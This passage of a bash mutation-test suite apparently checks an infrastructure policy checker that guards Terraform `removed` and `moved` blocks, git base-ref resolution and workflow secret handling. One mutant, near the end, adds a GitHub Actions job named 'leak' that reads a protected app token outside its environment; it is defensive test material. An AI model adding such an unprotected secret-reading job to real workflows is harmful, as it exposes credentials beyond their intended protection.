if mutate g4h-1-removed-sole-copy "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 6 '$a\removed {\n  from = hcloud_volume.inngest_redis_luks\n  lifecycle {\n    destroy = false\n  }\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-1.tsv" ""
  mutant_red g4h-1-removed-sole-copy wf_row "$T/mut/g4h-1.tsv" "G4h:"
fi
# Row 2 — a `moved` block renaming the volume (state-only): the address the pins name no longer exists.
MUTDIR="$(fixcopy g4h-2)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-2-moved-from-sole-copy "$MUTDIR/tree/apps/web-platform/infra/placement-group.tf" 4 '$a\moved {\n  from = hcloud_volume.inngest_redis_luks\n  to   = hcloud_volume.renamed\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-2.tsv" ""
  mutant_red g4h-2-moved-from-sole-copy wf_row "$T/mut/g4h-2.tsv" "G4h:"
fi
# Row 2b — the same through `to`, and through an indexed address: neither attribute nor an index suffix may hide it.
MUTDIR="$(fixcopy g4h-2b)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-2b-moved-to-sole-copy-indexed "$MUTDIR/tree/apps/web-platform/infra/placement-group.tf" 4 '$a\moved {\n  from = hcloud_volume.elsewhere\n  to   = hcloud_volume.workspaces_luks["web-1"]\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-2b.tsv" ""
  mutant_red g4h-2b-moved-to-sole-copy-indexed wf_row "$T/mut/g4h-2b.tsv" "G4h:"
fi
# Row 3 — SECOND-MEMBER: a compliant `removed` block for an UNPROTECTED address first, then a second one for a Doppler
# parent. A scan that stopped at the first compliant block would stay green.
MUTDIR="$(fixcopy g4h-3)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-3-second-member-doppler-parent "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 12 '$a\removed {\n  from = doppler_service_token.unrelated\n  lifecycle {\n    destroy = false\n  }\n}\nremoved {\n  from = doppler_environment.inngest_prd\n  lifecycle {\n    destroy = false\n  }\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-3.tsv" ""
  mutant_red g4h-3-second-member-doppler-parent wf_row "$T/mut/g4h-3.tsv" "G4h:"
fi
# Must-pass — a `removed` block for an UNPROTECTED address with `lifecycle { destroy = false }` (the G4a shape) is green.
MUTDIR="$(fixcopy g4h-mp)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-mp-unprotected-removed "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 6 '$a\removed {\n  from = doppler_service_token.unrelated\n  lifecycle {\n    destroy = false\n  }\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-mp.tsv" ""
  if wf_row "$T/mut/g4h-mp.tsv" "G4h:" && grep -q "^ok$(printf '\t')G4h: " "$T/mut/g4h-mp.tsv" \
     && grep -q '^IPT_G4H=removed:7 moved:1 probe:1 hits:0$' "$T/mut/g4h-mp.tsv.err"; then
    pass "M-g4h-mp-unprotected-removed: a compliant removed block for an unprotected address is ACCEPTED by G4h"
  else
    fail "M-g4h-mp-unprotected-removed: G4h refused a compliant removed block for an unprotected address" "$(grep G4h "$T/mut/g4h-mp.tsv" | cut -c1-240)"
  fi
fi
# Row 4 — `doppler_environment.inngest_prd` deleted from G4_PROTECTED while its `removed` block stays. G4h itself goes green
# (the address left the set), so the EXACT-SET row (G4h2) is what must red; the mutant is a copy of the checker.
MUTDIR="$(fixcopy g4h-4)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4h-4.py" || { printf 'FAIL SETUP: g4h-4 checker copy\n' >&2; exit 1; }
if mutate g4h-4-removed-block-stays "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 6 '$a\removed {\n  from = doppler_environment.inngest_prd\n  lifecycle {\n    destroy = false\n  }\n}' \
   && mutate g4h-4-protected-entry-deleted "$T/ipt-g4h-4.py" 1 '/^    "doppler_environment\.inngest_prd",$/d'; then
  python3 "$T/ipt-g4h-4.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4h-4.tsv" 2> "$T/mut/g4h-4.tsv.err"
  mutant_red g4h-4-protected-entry-deleted wf_row "$T/mut/g4h-4.tsv" "G4h2:"
fi
# Row 5 — DISPATCH NON-VACUITY: the `moved` collector reads zero blocks (opener regex broken) on a fixture that holds a
# `moved` block over a sole-copy address. The collector probe must fail G4h; without it the moved clause is vacuously green.
MUTDIR="$(fixcopy g4h-5)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4h-5.py" || { printf 'FAIL SETUP: g4h-5 checker copy\n' >&2; exit 1; }
if mutate g4h-5-moved-in-fixture "$MUTDIR/tree/apps/web-platform/infra/placement-group.tf" 4 '$a\moved {\n  from = hcloud_volume.inngest_redis_luks\n  to   = hcloud_volume.renamed\n}' \
   && mutate g4h-5-collector-blind "$T/ipt-g4h-5.py" 2 "/^MOVED_OPEN = /s/moved/movedX/"; then
  python3 "$T/ipt-g4h-5.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4h-5.tsv" 2> "$T/mut/g4h-5.tsv.err"
  if grep -q '^IPT_G4H=.* moved:0 probe:0 ' "$T/mut/g4h-5.tsv.err"; then
    mutant_red g4h-5-collector-blind wf_row "$T/mut/g4h-5.tsv" "G4h:"
  else
    fail "M-g4h-5-collector-blind: the blinded collector did not read zero moved blocks" "$(grep IPT_G4H "$T/mut/g4h-5.tsv.err")"
  fi
fi
# Row 6 — an INDENTED `moved` block over the volume. HCL ignores indentation; an opener anchored at column 0 read zero
# blocks here and left G4h and G4h2 green.
MUTDIR="$(fixcopy g4h-6)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-6-indented-moved-sole-copy "$MUTDIR/tree/apps/web-platform/infra/placement-group.tf" 4 '$a\  moved {\n    from = hcloud_volume.inngest_redis_luks\n    to   = hcloud_volume.renamed\n  }'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-6.tsv" ""
  mutant_red g4h-6-indented-moved-sole-copy wf_row "$T/mut/g4h-6.tsv" "G4h:"
fi
# Row 7 — an INDENTED `removed` block over a Doppler parent, compliant in every other respect (from + destroy = false).
MUTDIR="$(fixcopy g4h-7)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-7-indented-removed-doppler-parent "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 6 '$a\  removed {\n    from = doppler_environment.inngest_prd\n    lifecycle {\n      destroy = false\n    }\n  }'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-7.tsv" ""
  mutant_red g4h-7-indented-removed-doppler-parent wf_row "$T/mut/g4h-7.tsv" "G4h:"
fi
# Must-pass — a `removed` / `moved` look-alike that is NOT a block: a line comment, a heredoc body (indented, as a shell
# or JSON payload would carry it) and a block comment, all naming sole-copy addresses. The scan runs on comment- and
# heredoc-blanked text, so G4h stays green and the collector counts are the control's.
MUTDIR="$(fixcopy g4h-8)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-8-lookalikes-in-comment-and-heredoc "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 19 '$a\# removed {\n#   from = hcloud_volume.inngest_redis_luks\n# }\nlocals {\n  g4h_note = <<-EOT\n    moved {\n      from = hcloud_volume.inngest_redis_luks\n      to   = hcloud_volume.renamed\n    }\n    removed {\n      from = doppler_environment.inngest_prd\n    }\n  EOT\n}\n/*\n  moved {\n    from = hcloud_volume.inngest_redis_luks\n  }\n*/'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-8.tsv" ""
  if wf_row "$T/mut/g4h-8.tsv" "G4h:" && grep -q "^ok$(printf '\t')G4h: " "$T/mut/g4h-8.tsv" && grep -q "^ok$(printf '\t')G4h2: " "$T/mut/g4h-8.tsv" \
     && grep -q '^IPT_G4H=removed:6 moved:1 probe:1 hits:0$' "$T/mut/g4h-8.tsv.err" \
     && grep -q '^IPT_G4H4=raw_removed:7 raw_moved:3 scrubbed_removed:6 scrubbed_moved:1$' "$T/mut/g4h-8.tsv.err" && wf_red "$T/mut/g4h-8.tsv" "G4h4:"; then
    pass "M-g4h-8-lookalikes: a removed/moved look-alike in a comment, a heredoc body and a block comment is NOT read as a block (G4h stays green, counts unchanged; G4h4 reds on the 3 look-alikes the raw grep sees, by design)"
  else
    fail "M-g4h-8-lookalikes: G4h read a comment or heredoc look-alike as a block, or the collector counts drifted" "$(grep -E 'G4h' "$T/mut/g4h-8.tsv" | cut -c1-240) $(grep IPT_G4H "$T/mut/g4h-8.tsv.err")"
  fi
fi
# Rows g4h-9 / g4h-10 — the hcl_code_only scrubber's lexing, pinned by the third probe (_p3): each is a COPY of the checker
# with one branch neutered, run over the unmutated fixture. Neutering the `#`/`//` comment branch (g4h-9) or the string
# tracking (g4h-10) lets a `/*` or `<<EOF` inside a comment or string open a block comment / heredoc to EOF, which
# blanks a real `removed {` that follows; the probe reads fewer blocks and G4h reds ("moved collector probe failed").
MUTDIR="$(fixcopy g4h-9)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4h-9.py" || { printf 'FAIL SETUP: g4h-9 checker copy\n' >&2; exit 1; }
if mutate g4h-9-line-comment-branch-neutered "$T/ipt-g4h-9.py" 2 '/^        if c == "#" or text\.startswith\("\/\/", i\):$/s/.*/        if False:/'; then
  python3 "$T/ipt-g4h-9.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4h-9.tsv" 2> "$T/mut/g4h-9.tsv.err"
  mutant_red g4h-9-line-comment-branch-neutered wf_row "$T/mut/g4h-9.tsv" "G4h:"
fi
MUTDIR="$(fixcopy g4h-10)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4h-10.py" || { printf 'FAIL SETUP: g4h-10 checker copy\n' >&2; exit 1; }
if mutate g4h-10-string-tracking-neutered "$T/ipt-g4h-10.py" 2 "/^        if c == '\"':\$/s/.*/        if False:/"; then
  python3 "$T/ipt-g4h-10.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4h-10.tsv" 2> "$T/mut/g4h-10.tsv.err"
  mutant_red g4h-10-string-tracking-neutered wf_row "$T/mut/g4h-10.tsv" "G4h:"
fi
# Row g4h-11 — the LIVE-count pin (G4h4). An unterminated heredoc at the top of the file that holds the fixture's
# `removed` blocks makes hcl_code_only blank them to EOF: G4h itself stays green (a hidden block cannot be a hit; the
# fail-open case), so the count pin is the only row that can see it. Asserted both ways: G4h green, G4h4 red.
MUTDIR="$(fixcopy g4h-11)"; assert_fixture_dir "$MUTDIR"
if mutate g4h-11-unterminated-heredoc-hides-removed "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 1 '1i\x = <<EOT'; then
  fixcensus "$MUTDIR" "$T/mut/g4h-11.tsv" ""
  if grep -q "^ok$(printf '\t')G4h: " "$T/mut/g4h-11.tsv"; then
    mutant_red g4h-11-unterminated-heredoc-hides-removed wf_row "$T/mut/g4h-11.tsv" "G4h4:"
  else
    fail "M-g4h-11-unterminated-heredoc-hides-removed: G4h was not green, so the fixture does not model the fail-open case" "$(grep -E 'G4h' "$T/mut/g4h-11.tsv" | cut -c1-240)"
  fi
fi
# Row g4c-read-tf — Guard 4's declared-address reader must scrub. A copy of the checker whose read_tf returns the raw file
# reads a resource wrapped in a multi-line comment as declared; the G4c reader probe reds.
MUTDIR="$(fixcopy g4c-read-tf)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4c-read-tf.py" || { printf 'FAIL SETUP: g4c-read-tf checker copy\n' >&2; exit 1; }
if mutate g4c-read-tf-unscrubbed "$T/ipt-g4c-read-tf.py" 2 '/^    return hcl_code_only\(open\(path, /s/.*/    return open(path, encoding="utf-8", errors="replace").read()/'; then
  python3 "$T/ipt-g4c-read-tf.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4c-read-tf.tsv" 2> "$T/mut/g4c-read-tf.tsv.err"
  mutant_red g4c-read-tf-unscrubbed wf_row "$T/mut/g4c-read-tf.tsv" "G4c:"
fi
# Row presence — G4 row PRESENCE (a count floor cannot tell a renamed or dropped row from a duplicated one), as G6h2/G7h2
# do for their guards: the pin must RED when G4h is removed from a copy of the control TSV.
G4_ROW_IDS="G4a G4b G4c G4d G4e G4f G4g G4h G4h2 G4h4"
# rows_present <tsv> <ids> — shared by g4_present/g6_present/g7_present (one idiom, three row-id lists): rc 0 = every id present, 1 = one absent, 2 = UNRESOLVED (TSV missing or empty).
rows_present() { [ -s "$1" ] || { printf 'UNRESOLVED: census TSV %s is missing or empty\n' "$1" >&2; return 2; }; local id; for id in $2; do awk -F'\t' -v p="$id: " 'index($2, p) == 1 { f = 1 } END { exit f ? 0 : 1 }' "$1" || return 1; done; }
g4_present() { rows_present "$1" "$G4_ROW_IDS"; }
if g4_present "$T/live.tsv" && g4_present "$T/control.tsv"; then
  pass "G4h3: every named G4 row id ($G4_ROW_IDS) is present in the live and the control census"
else
  fail "G4h3: a named G4 row id is missing from the live or the control census"
fi
grep -v "$(printf '\tG4h: ')" "$T/control.tsv" > "$T/mut/g4h-presence.tsv"
if [ "$(grep -c . "$T/mut/g4h-presence.tsv")" -eq "$(( $(grep -c . "$T/control.tsv") - 1 ))" ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g4h-presence-row-missing: exactly one G4 row (G4h) removed from a copy of the control TSV"
  mutant_red g4h-presence-row-missing g4_present "$T/mut/g4h-presence.tsv"
else
  fail "M-g4h-presence-row-missing: the removal did not land on exactly one line"
fi

# ── G4c base-resolution legs (#9956): the PRODUCTION resolve_base_ref + materialize_base_dir
# path over a synthetic git repo. The compliant fixture's static `$FIX/base` tree cannot reach
# these semantics — the base there is handed to ipt.py already materialized. Here the base is
# RESOLVED from git history: M0 declares A, B, B2, RK; refs/remotes/origin/main is M1 = M0 plus
# terraform_data.main_c, the stand-in for a resource block main adds after the fork point (the
# #9956/#8904 false-red class: a stale checkout diffed against the moving tip reports it as an
# orphan). HEAD variants differ per leg; merge-base(HEAD, origin/main) is M0 for every leg
# except b8's orphan HEAD (which exercises the fallback arm). Only the
# G4c TSV row is read — unrelated fixture-row verdicts are out of scope by convention.
G4GIT="$T/g4git"; assert_fixture_dir "$G4GIT"
mkdir -p "$G4GIT/repo/apps/web-platform/infra/git-data-root-key" "$G4GIT/repo/apps/web-platform/infra/lb-staging" "$G4GIT/repo/.github" \
  || { printf 'FAIL SETUP: g4git mkdir\n' >&2; exit 1; }
cp -r "$FIX/tree/.github/." "$G4GIT/repo/.github/" \
  || { printf 'FAIL SETUP: g4git .github copy\n' >&2; exit 1; }
cat > "$G4GIT/repo/apps/web-platform/infra/main.tf" <<'EOF'
resource "terraform_data" "base_a" {}
resource "terraform_data" "base_b" {}
resource "terraform_data" "base_b2" {}
EOF
cat > "$G4GIT/repo/apps/web-platform/infra/git-data-root-key/main.tf" <<'EOF'
resource "terraform_data" "base_rk" {}
EOF
# The third GUARD4_ROOTS member (#11652): every fixture ref must carry lb-staging, or the materializer's empty-listing
# arm reds each leg 'base unavailable' (fail-closed by design; the fixture models a repo where all three roots exist).
cat > "$G4GIT/repo/apps/web-platform/infra/lb-staging/main.tf" <<'EOF'
resource "terraform_data" "base_lb" {}
EOF
# _g4git — git against the fixture repo under the env -u scrub convention (hook-reachable code).
_g4git() { env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE git -C "$G4GIT/repo" "$@"; }
_g4git init -q -b main \
  && _g4git add -A && _g4git commit -qm "M0: base declares A B B2 RK" \
  || { printf 'FAIL SETUP: g4git M0\n' >&2; exit 1; }
G4_M0="$(_g4git rev-parse HEAD)"
printf 'resource "terraform_data" "main_c" {}\n' >> "$G4GIT/repo/apps/web-platform/infra/main.tf"
_g4git add -A && _g4git commit -qm "M1: main adds C post-fork" \
  || { printf 'FAIL SETUP: g4git M1\n' >&2; exit 1; }
G4_M1="$(_g4git rev-parse HEAD)"
_g4git update-ref refs/remotes/origin/main "$G4_M1" || { printf 'FAIL SETUP: g4git origin/main\n' >&2; exit 1; }
# M2 — a ref whose git-data-root-key dir holds only non-.tf content, the driver for b9's
# per-root floor arm (a root that lists but contributes zero .tf).
_g4git rm -q apps/web-platform/infra/git-data-root-key/main.tf \
  && mkdir -p "$G4GIT/repo/apps/web-platform/infra/git-data-root-key" \
  && printf 'placeholder\n' > "$G4GIT/repo/apps/web-platform/infra/git-data-root-key/README" \
  && _g4git add -A && _g4git commit -qm "M2: root-key holds no .tf" \
  || { printf 'FAIL SETUP: g4git M2\n' >&2; exit 1; }
G4_M2="$(_g4git rev-parse HEAD)"

# g4git_row <out-tsv> [<ref>] — resolve the base over the fixture repo, materialize it through
# the production helper, run the census on the repo's working tree. The IPT_BASE_REF scrub is
# load-bearing: it is a documented operator seam for the LIVE arm, and an ambient export must
# not silently change which resolution arm a fixture leg exercises. It is spelled `unset` inside
# the substitution — `env -u` cannot exec a shell FUNCTION (measured: ref="" → every leg
# 'base unavailable'). When <ref> is passed it is materialized verbatim (the override legs
# resolve it themselves first).
g4git_row() {
  local out="$1" dest ref
  dest="$T/g4base/$(basename "$out" .tsv)"
  assert_fixture_dir "$out"
  if [ "${2+set}" = set ]; then
    ref="$2"
  else
    # Helper markers are appended to the leg's .err so the per-leg artifact carries the
    # resolution+materialization story (and the deliberate failures in b7/b8d/b9 don't print
    # untagged `=fail` lines to the suite's merged stderr).
    ref="$(unset IPT_BASE_REF; resolve_base_ref "$G4GIT/repo" 2>>"$out.err")"
  fi
  assert_fixture_dir "$dest"
  materialize_base_dir "$G4GIT/repo" "$ref" "$dest" 2>>"$out.err" || dest=""
  python3 "$T/ipt.py" "$G4GIT/repo/.github" "$G4GIT/repo" "" "$dest" > "$out" 2>>"$out.err"
}
# g4c_detail <tsv> — the G4c row's detail field (orphans list / "base unavailable").
g4c_detail() { awk -F'\t' 'index($2, "G4c:") == 1 { print $3; exit }' "$1"; }

# b1 — resolution sanity: with HEAD at M0 the resolved base IS M0, not the M1 tip — and the
# merge-base arm announces itself on stderr. Both direct resolves are `unset`-scrubbed like
# g4git_row: without it an ambient IPT_BASE_REF reroutes the leg to the override arm (red via
# the marker clause — and a value-only assertion would have passed it silently).
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat checkout\n' >&2; exit 1; }
_r1="$(unset IPT_BASE_REF; resolve_base_ref "$G4GIT/repo" 2>"$T/g4b1-resolve.err")"
if [ "$_r1" = "$G4_M0" ] && grep -q '^IPT_G4C_BASE_ARM=merge-base' "$T/g4b1-resolve.err"; then
  pass "G4c-b1: resolve_base_ref returns the merge-base (${G4_M0:0:10}), not the origin/main tip"
else
  fail "G4c-b1: resolve_base_ref did not return the merge-base" "want $G4_M0 got $(unset IPT_BASE_REF; resolve_base_ref "$G4GIT/repo" 2>/dev/null)"
fi

# b2 — the #9956 regression: HEAD == M0 while origin/main carries the post-fork addition C.
# The tip diff reported C as an orphan; the merge-base diff must not (GREEN row present+ok —
# grep, not wf_row, so an ABSENT row cannot read as green). The checkout is restated: every
# mutating leg re-anchors its own HEAD, so a leg order change can never silently lose this
# arm's precondition.
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat checkout\n' >&2; exit 1; }
g4git_row "$T/g4b2-fork.tsv"
if grep -q "^ok$(printf '\t')G4c:" "$T/g4b2-fork.tsv"; then
  pass "G4c-b2: a resource origin/main adds after the fork point is not attributed to the diff as a deletion"
else
  fail "G4c-b2: a post-fork main-side addition read as an orphan (tip-diff regression)" "$(g4c_detail "$T/g4b2-fork.tsv")"
fi

# b3 — a real unclaimed deletion still reds: HEAD deletes base_b with no `removed` block; the
# orphan list names base_b and never main_c.
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat reset\n' >&2; exit 1; }
cat > "$G4GIT/repo/apps/web-platform/infra/main.tf" <<'EOF'
resource "terraform_data" "base_a" {}
resource "terraform_data" "base_b2" {}
EOF
_g4git add -A && _g4git commit -qm "del base_b unclaimed" || { printf 'FAIL SETUP: g4git del-b\n' >&2; exit 1; }
g4git_row "$T/g4b3-del.tsv"
if wf_red "$T/g4b3-del.tsv" "G4c:"; then
  pass "G4c-b3: an unclaimed resource-block deletion at HEAD turns G4c RED under the merge-base"
else
  fail "G4c-b3: a real deletion stayed GREEN — the guard lost its true-positive arm" "$(g4c_detail "$T/g4b3-del.tsv")"
fi
_d="$(g4c_detail "$T/g4b3-del.tsv")"
if [[ "$_d" == *"terraform_data.base_b'"* && "$_d" != *"main_c"* ]]; then
  pass "G4c-b3d: the orphan list names base_b and not the post-fork main_c"
else
  fail "G4c-b3d: the orphan list does not isolate base_b" "$_d"
fi

# b4 — second-member-after-compliant-first: HEAD deletes only base_b2 of {A, B, B2}; orphans
# names base_b2 and not base_b (quote-terminated: 'base_b2' must not satisfy a 'base_b' match).
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat reset\n' >&2; exit 1; }
cat > "$G4GIT/repo/apps/web-platform/infra/main.tf" <<'EOF'
resource "terraform_data" "base_a" {}
resource "terraform_data" "base_b" {}
EOF
_g4git add -A && _g4git commit -qm "del base_b2 unclaimed" || { printf 'FAIL SETUP: g4git del-b2\n' >&2; exit 1; }
g4git_row "$T/g4b4-del2.tsv"
if wf_red "$T/g4b4-del2.tsv" "G4c:"; then
  pass "G4c-b4: deleting the second of two base-declared resources turns G4c RED"
else
  fail "G4c-b4: the second-member deletion stayed GREEN" "$(g4c_detail "$T/g4b4-del2.tsv")"
fi
_d="$(g4c_detail "$T/g4b4-del2.tsv")"
if [[ "$_d" == *"terraform_data.base_b2'"* && "$_d" != *"terraform_data.base_b'"* ]]; then
  pass "G4c-b4d: the orphan list names base_b2 and not base_b"
else
  fail "G4c-b4d: the orphan list does not isolate base_b2" "$_d"
fi

# b5 — the claim path is intact under the new base: HEAD deletes base_b but carries
# `removed { from = terraform_data.base_b; lifecycle { destroy = false } }` → forgotten_addrs
# covers it → GREEN.
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat reset\n' >&2; exit 1; }
cat > "$G4GIT/repo/apps/web-platform/infra/main.tf" <<'EOF'
resource "terraform_data" "base_a" {}
resource "terraform_data" "base_b2" {}
removed {
  from = terraform_data.base_b

  lifecycle {
    destroy = false
  }
}
EOF
_g4git add -A && _g4git commit -qm "del base_b claimed" || { printf 'FAIL SETUP: g4git del-claimed\n' >&2; exit 1; }
g4git_row "$T/g4b5-claimed.tsv"
if grep -q "^ok$(printf '\t')G4c:" "$T/g4b5-claimed.tsv"; then
  pass "G4c-b5: a deletion claimed by a removed{destroy=false} block stays GREEN under the merge-base"
else
  fail "G4c-b5: a claimed deletion went RED — the claim path broke under the new base" "$(g4c_detail "$T/g4b5-claimed.tsv")"
fi

# b6 — the override is honored verbatim: IPT_BASE_REF=<M1 tip> on the same HEAD==M0 fixture
# reproduces the pre-#9956 tip semantics (C reads as an orphan), proving the fixture
# discriminates old vs new rather than passing under both. The env-prefix runs inside the
# command substitution's own subshell, so the override cannot leak into the later legs — and
# g4git_row's `unset` scrub is bypassed by passing the resolved ref explicitly.
_g4git checkout -q -B feat "$G4_M0" || { printf 'FAIL SETUP: g4git feat reset\n' >&2; exit 1; }
_r6="$(IPT_BASE_REF="$G4_M1" resolve_base_ref "$G4GIT/repo" 2>"$T/g4b6-resolve.err")"
if [ "$_r6" = "$G4_M1" ] && grep -q '^IPT_G4C_BASE_ARM=override' "$T/g4b6-resolve.err"; then
  g4git_row "$T/g4b6-override.tsv" "$_r6"
  _d="$(g4c_detail "$T/g4b6-override.tsv")"
  if wf_red "$T/g4b6-override.tsv" "G4c:" && [[ "$_d" == *"terraform_data.main_c'"* ]]; then
    pass "G4c-b6: IPT_BASE_REF=<tip> materializes the tip verbatim and C reads as an orphan (the fixture discriminates old vs new semantics)"
  else
    fail "G4c-b6: the override arm did not reproduce tip semantics" "$(g4c_detail "$T/g4b6-override.tsv")"
  fi
else
  fail "G4c-b6: resolve_base_ref did not honor the IPT_BASE_REF override verbatim" "want $G4_M1 got $_r6"
fi

# b8 — merge-base-fails-with-tip-resolvable arm: an orphan-history HEAD shares no ancestor with
# origin/main, so resolution must return the fallback literal AND announce the arm on stderr —
# a silent fallback restores the #9956 false-red class with nothing observable. The materialized
# base then exercises tip semantics: main_c reads as an orphan, exactly as pre-#9956.
_g4git checkout -q --orphan g4-orphan || { printf 'FAIL SETUP: g4git orphan checkout\n' >&2; exit 1; }
_g4git add -A && _g4git commit -qm "orphan HEAD, no common ancestor" || { printf 'FAIL SETUP: g4git orphan commit\n' >&2; exit 1; }
_r8="$(unset IPT_BASE_REF; resolve_base_ref "$G4GIT/repo" 2>"$T/g4b8-resolve.err")"
if [ "$_r8" = "refs/remotes/origin/main" ] && grep -q '^IPT_G4C_BASE_ARM=fallback' "$T/g4b8-resolve.err"; then
  pass "G4c-b8: merge-base failure with a resolvable tip falls back AND announces the arm on stderr"
else
  fail "G4c-b8: the fallback arm did not engage or did not announce" "ref=$_r8 err=$(head -2 "$T/g4b8-resolve.err")"
fi
g4git_row "$T/g4b8-fallback.tsv"
_d="$(g4c_detail "$T/g4b8-fallback.tsv")"
if wf_red "$T/g4b8-fallback.tsv" "G4c:" && [[ "$_d" == *"terraform_data.main_c'"* ]]; then
  pass "G4c-b8d: the fallback arm exercises tip semantics — main_c reads as an orphan"
else
  fail "G4c-b8d: the fallback arm did not reproduce tip semantics" "$(g4c_detail "$T/g4b8-fallback.tsv")"
fi

# b7 — fail-closed preserved: with origin/main deleted and IPT_BASE_REF unset, resolution
# returns the fallback literal, the materialization cannot list it, and the row reports
# "base unavailable". The update-ref -d is safe because the ref is restored immediately after
# this leg — the restore, not leg order, is what keeps later legs on the full fixture.
_g4git update-ref -d refs/remotes/origin/main || { printf 'FAIL SETUP: g4git delete origin/main\n' >&2; exit 1; }
g4git_row "$T/g4b7-nobase.tsv"
_d="$(g4c_detail "$T/g4b7-nobase.tsv")"
if wf_red "$T/g4b7-nobase.tsv" "G4c:" && [ "$_d" = "base unavailable" ]; then
  pass "G4c-b7: no origin/main and no IPT_BASE_REF fails closed as 'base unavailable'"
else
  fail "G4c-b7: the unresolvable-base arm did not fail closed" "$(g4c_detail "$T/g4b7-nobase.tsv")"
fi
# Restore the ref so a later-appended leg starts from the full fixture state, not b7's deletion.
_g4git update-ref refs/remotes/origin/main "$G4_M1" || { printf 'FAIL SETUP: g4git restore origin/main\n' >&2; exit 1; }

# b9 — the per-root floor arm: a base ref whose root-key dir lists only non-.tf content fails
# materialization (the root would read base_declared={}, blind-greening its deletions), the
# materialize step names itself on stderr, and the census row reports 'base unavailable'.
_d9="$T/g4base/b9mat"; assert_fixture_dir "$_d9"
materialize_base_dir "$G4GIT/repo" "$G4_M2" "$_d9" 2>"$T/g4b9-mat.err" || _d9=""
if [ -z "$_d9" ] && grep -q '^IPT_G4C_BASE_MATERIALIZE=fail step=floor root=apps/web-platform/infra/git-data-root-key' "$T/g4b9-mat.err"; then
  pass "G4c-b9: a base ref whose root contributes zero .tf fails materialization and names the floor step"
else
  fail "G4c-b9: the per-root floor arm did not fire or did not announce" "err=$(head -2 "$T/g4b9-mat.err")"
fi
g4git_row "$T/g4b9-floor.tsv" "$G4_M2"
_d="$(g4c_detail "$T/g4b9-floor.tsv")"
if wf_red "$T/g4b9-floor.tsv" "G4c:" && [ "$_d" = "base unavailable" ]; then
  pass "G4c-b9d: the floor arm reaches the census row as 'base unavailable', never vacuous green"
else
  fail "G4c-b9d: the floor arm did not fail closed at the row" "$(g4c_detail "$T/g4b9-floor.tsv")"
fi

# parity — the bash materialization root list and ipt.py's GUARD4_ROOTS must enumerate the same
# set: a root added to ONE side alone leaves that root censused at HEAD with no materialized
# base (or materialized but never scanned), and its deletions slip silently. Extract both lists
# by their literal anchors and compare as sets. The py side takes the LAST assignment (python
# binds last); the sh side anchors on the code shape (an indented `for _r in apps/`, which a
# comment line or a differently-rooted loop cannot satisfy). Residual: a column-0
# `GUARD4_ROOTS +=`/`append` or an indented rebind escapes the py anchor, and a second
# `for _r in apps/` above the function would shadow the sh side — accepted grep-parity limits.
_g4_py_roots="$(grep -E '^GUARD4_ROOTS *=' "$T/ipt.py" | tail -1 | grep -oE '"apps/[^"]+"' | tr -d '"' | sort)"
_g4_sh_roots="$(grep -m1 '^[[:space:]]*for _r in apps/' "${BASH_SOURCE[0]}" | grep -oE 'apps/[a-z0-9_/-]+' | sort)"
if [ -n "$_g4_py_roots" ] && [ "$_g4_py_roots" = "$_g4_sh_roots" ]; then
  pass "G4c-parity: materialize_base_dir's root list equals ipt.py's GUARD4_ROOTS"
else
  fail "G4c-parity: the bash and python root lists diverged" "bash={$_g4_sh_roots} python={$_g4_py_roots}"
fi

# ── Guard 6 (#8609): the soleur-github-app read token stays in Tier B ───────────────────
# Row a — REORDER: after the compliant Tier-B job, a SECOND job with no `environment:` reads the
# token. The scan must not stop at the first (compliant) referencing job.
MUTDIR="$(fixcopy g6a)"; assert_fixture_dir "$MUTDIR"
if mutate g6a-second-job-no-environment "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 6 '$a\  leak:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo "$T" > /dev/null\n        env:\n          T: ${{ env.TF_VAR_github_app_runtime_doppler_token }}'; then
  fixcensus "$MUTDIR" "$T/mut/g6a.tsv" ""
  mutant_red g6a-second-job-no-environment wf_row "$T/mut/g6a.tsv" "G6a:"
fi
# Row a, second arm — a Tier-B environment on a `pull_request` workflow: the environment
